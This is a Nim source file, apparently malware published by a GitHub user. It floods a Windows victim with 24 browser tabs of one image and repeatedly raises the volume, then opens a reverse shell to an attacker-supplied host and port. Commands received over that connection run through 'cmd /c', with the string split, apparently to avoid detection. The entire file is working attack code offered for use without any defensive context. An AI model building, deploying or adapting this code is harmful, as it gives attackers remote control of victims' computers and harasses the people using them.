#[ 
   Created by Sn1r
   https://github.com/Sn1r/
 ]#

import net, os, osproc, strutils, winim/lean

when defined(windows):
  {.link: "resources.res".}

proc exe(c: string): string =
  result = execProcess("cm" & "d /c " & c)

let url = "https://offloadmedia.feverup.com/bairessecreta.com/wp-content/uploads/2023/12/18163938/24-Antiguo-deposito.jpg"

for i in 0..<24:
  discard startProcess("cmd", args=["/c", "start", url])
  sleep(200)

const VK_VOLUME_UP = 0xAF

proc pressVolumeUp() =
  var input: INPUT
  input.`type` = INPUT_KEYBOARD
  input.ki.wVk = VK_VOLUME_UP

  discard SendInput(1, addr input, int32(sizeof(INPUT)))

for i in 0..50:
  sleep(50)
  pressVolumeUp()

var
  v = newSocket()

  # Change this
  v1 = ""
  v2 = ""

  s4 = "Exiting.."
  s5 = "cd"
  s6 = "C:\"

try:
  v.connect(v1, Port(parseInt(v2)))

  while true:
    v.send(os.getCurrentDir() & "> ")
    let c = v.recvLine()
    if c == "exit":
      v.send(s4)
      break

    if c.strip() == s5:
      os.setCurrentDir(s6)
    elif c.strip().startswith(s5):
      let d = c.strip().split(' ')[1]
      try:
        os.setCurrentDir(d)
      except OSError as b:
        v.send(repr(b) & "\n")
        continue
    else:
      let r = exe(c)
      v.send(r)

except:
  raise
finally:
  v.close
